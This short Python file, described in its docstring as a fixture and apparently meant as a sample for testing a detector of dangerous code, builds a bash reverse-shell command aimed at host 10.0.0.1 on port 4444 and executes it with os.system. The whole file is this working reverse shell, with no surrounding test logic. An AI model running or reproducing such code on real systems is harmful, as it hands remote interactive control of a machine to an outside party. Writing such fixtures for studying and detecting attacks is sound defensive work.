"""Reverse shell built and executed (fixture)."""
import os
host = "10.0.0.1"
payload = f"bash -i >& /dev/tcp/{host}/4444 0>&1"
os.system(payload)
